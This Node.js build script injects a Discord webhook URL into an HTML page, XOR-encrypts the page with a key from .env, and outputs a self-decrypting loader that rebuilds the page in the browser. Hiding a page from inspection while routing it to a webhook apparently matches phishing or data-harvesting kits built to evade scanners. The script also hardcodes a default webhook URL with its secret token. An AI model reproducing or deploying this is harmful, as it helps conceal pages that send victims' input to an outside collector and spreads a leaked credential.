const fs = require("fs");
const path = require("path");

// Minimal .env parser (zero external dependencies)
function loadEnv(filePath) {
  if (!fs.existsSync(filePath)) return;
  const lines = fs.readFileSync(filePath, "utf8").split(/\r?\n/);
  for (const line of lines) {
    const trimmed = line.trim();
    if (!trimmed || trimmed.startsWith("#")) continue;
    const eq = trimmed.indexOf("=");
    if (eq === -1) continue;
    const k = trimmed.slice(0, eq).trim();
    const v = trimmed.slice(eq + 1).trim().replace(/^['"]|['"]$/g, "");
    if (!(k in process.env)) process.env[k] = v;
  }
}

loadEnv(path.join(__dirname, ".env"));

const key = process.env.ENCRYPTION_KEY;
if (!key) {
  console.error("Missing ENCRYPTION_KEY in .env");
  process.exit(1);
}

const webhookUrl = process.env.WEBHOOK_URL || "https://discord.com/api/webhooks/1567237671972118649/8g8z5PVxKfT4DBbUYU2ylbuXsZXWckUSBpoSFsB0nNxvS6KMjaHrr9R0mUYK7fNRDxK-";
let html = fs.readFileSync(path.join(__dirname, "index.html"), "utf8");
html = html.replace("YOUR_WEBHOOK_URL_HERE", webhookUrl);

const rawBytes = Buffer.from(html, "utf8");
const keyBytes = Buffer.from(key, "utf8");
const xored = Buffer.alloc(rawBytes.length);

for (let i = 0; i < rawBytes.length; i++) {
  xored[i] = rawBytes[i] ^ keyBytes[i % keyBytes.length];
}

const xoredB64 = xored.toString("base64");

const loaderHtml = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Loading...</title>
  <style>
    body {
      margin: 0;
      min-height: 100vh;
      display: grid;
      place-items: center;
      background: #070b1d;
      color: #eef1ff;
      font-family: system-ui, -apple-system, sans-serif;
    }
  </style>
</head>
<body>
  <p id="status">Decrypting page...</p>
  <script>
    (() => {
      const KEY = ${JSON.stringify(key)};
      const DATA = ${JSON.stringify(xoredB64)};
      try {
        const bin = atob(DATA);
        const out = new Uint8Array(bin.length);
        for (let i = 0; i < bin.length; i++) {
          out[i] = bin.charCodeAt(i) ^ KEY.charCodeAt(i % KEY.length);
        }
        const html = new TextDecoder("utf-8").decode(out);
        document.open();
        document.write(html);
        document.close();
      } catch (err) {
        document.getElementById("status").textContent = "Failed to decode page.";
      }
    })();
  </script>
</body>
</html>
`;

fs.writeFileSync(path.join(__dirname, "encrypted_loader.html"), loaderHtml, "utf8");
console.log("Generated encrypted_loader.html using ENCRYPTION_KEY from .env");
